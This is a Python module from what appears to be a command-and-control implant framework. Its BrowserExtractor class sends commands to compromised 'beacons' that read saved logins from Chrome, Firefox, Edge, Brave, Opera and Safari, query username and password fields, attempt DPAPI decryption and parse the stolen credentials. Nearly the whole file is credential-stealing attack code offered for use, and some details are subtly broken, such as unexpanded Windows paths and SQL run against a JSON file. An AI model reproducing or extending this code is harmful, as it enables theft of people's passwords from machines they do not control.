"""
Browser Extractor — Extract credentials from browsers
"""

import time
import json
from typing import Dict, List, Optional, Any

import sys
import os
sys.path.append(os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))))

from core.server import manager, db


class BrowserExtractor:
    """
    Browser credential extractor
    
    Supported browsers:
    - Chrome
    - Firefox
    - Edge
    - Brave
    - Opera
    - Safari (macOS)
    """
    
    BROWSERS = {
        "chrome": {
            "windows": "C:\\Users\\%USERNAME%\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Login Data",
            "linux": "~/.config/google-chrome/Default/Login Data",
            "macos": "~/Library/Application Support/Google/Chrome/Default/Login Data"
        },
        "firefox": {
            "windows": "C:\\Users\\%USERNAME%\\AppData\\Roaming\\Mozilla\\Firefox\\Profiles\\*.default\\logins.json",
            "linux": "~/.mozilla/firefox/*.default/logins.json",
            "macos": "~/Library/Application Support/Firefox/Profiles/*.default/logins.json"
        },
        "edge": {
            "windows": "C:\\Users\\%USERNAME%\\AppData\\Local\\Microsoft\\Edge\\User Data\\Default\\Login Data",
            "linux": "~/.config/microsoft-edge/Default/Login Data",
            "macos": "~/Library/Application Support/Microsoft Edge/Default/Login Data"
        },
        "brave": {
            "windows": "C:\\Users\\%USERNAME%\\AppData\\Local\\BraveSoftware\\Brave-Browser\\User Data\\Default\\Login Data",
            "linux": "~/.config/BraveSoftware/Brave-Browser/Default/Login Data",
            "macos": "~/Library/Application Support/BraveSoftware/Brave-Browser/Default/Login Data"
        },
        "opera": {
            "windows": "C:\\Users\\%USERNAME%\\AppData\\Roaming\\Opera Software\\Opera Stable\\Login Data",
            "linux": "~/.config/opera/Login Data",
            "macos": "~/Library/Application Support/com.operasoftware.Opera/Login Data"
        },
        "safari": {
            "macos": "~/Library/Application Support/com.apple.Safari/Login Data"
        }
    }
    
    @staticmethod
    def extract_browser(implant_id: str, browser: str) -> Optional[int]:
        """
        Extract credentials from a specific browser
        
        Args:
            implant_id: Beacon ID
            browser: Browser name (chrome, firefox, edge, brave, opera, safari)
            
        Returns:
            Task ID or None
        """
        implant = manager.get(implant_id)
        if not implant:
            return None
        
        platform = implant.get("platform", "windows").lower()
        browser_data = BrowserExtractor.BROWSERS.get(browser.lower(), {})
        path = browser_data.get(platform)
        
        if not path:
            return None
        
        return manager.add_task(
            implant_id,
            f'python3 -c "import sqlite3; conn = sqlite3.connect(\'{path}\'); cursor = conn.execute(\'SELECT username_value, password_value, signon_realm FROM logins\'); print(cursor.fetchall())" 2>/dev/null'
        )
    
    @staticmethod
    def extract_all(implant_id: str) -> Dict[str, Optional[int]]:
        """
        Extract credentials from all browsers
        
        Args:
            implant_id: Beacon ID
            
        Returns:
            Dictionary of browser -> task_id
        """
        results = {}
        for browser in BrowserExtractor.BROWSERS:
            results[browser] = BrowserExtractor.extract_browser(implant_id, browser)
        return results
    
    @staticmethod
    def extract_firefox_json(implant_id: str) -> Optional[int]:
        """
        Extract Firefox credentials from logins.json
        
        Args:
            implant_id: Beacon ID
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            'python3 -c "import json; f = open(\'logins.json\'); data = json.load(f); print(data)" 2>/dev/null'
        )
    
    @staticmethod
    def decrypt_chrome_password(implant_id: str, encrypted: str) -> Optional[int]:
        """
        Decrypt Chrome password (requires DPAPI or AES-GCM)
        
        Args:
            implant_id: Beacon ID
            encrypted: Encrypted password string
            
        Returns:
            Task ID or None
        """
        # Chrome uses DPAPI on Windows, AES-GCM on Linux/macOS
        return manager.add_task(
            implant_id,
            f'python3 -c "import win32crypt; print(win32crypt.CryptUnprotectData({encrypted}))" 2>/dev/null'
        )
    
    @staticmethod
    def parse_browser_output(output: str, browser: str) -> List[Dict[str, str]]:
        """
        Parse browser extraction output
        
        Args:
            output: Raw output from extraction
            browser: Browser name
            
        Returns:
            List of credential dictionaries
        """
        credentials = []
        
        # Parse tuple format
        import re
        matches = re.findall(r"\(['\"]([^'\"]+)['\"],\s*['\"]([^'\"]+)['\"],\s*['\"]([^'\"]+)['\"]\)", output)
        
        for match in matches:
            cred = {
                "browser": browser,
                "username": match[0],
                "password": match[1] if len(match) > 1 else "",
                "url": match[2] if len(match) > 2 else ""
            }
            credentials.append(cred)
        
        return credentials
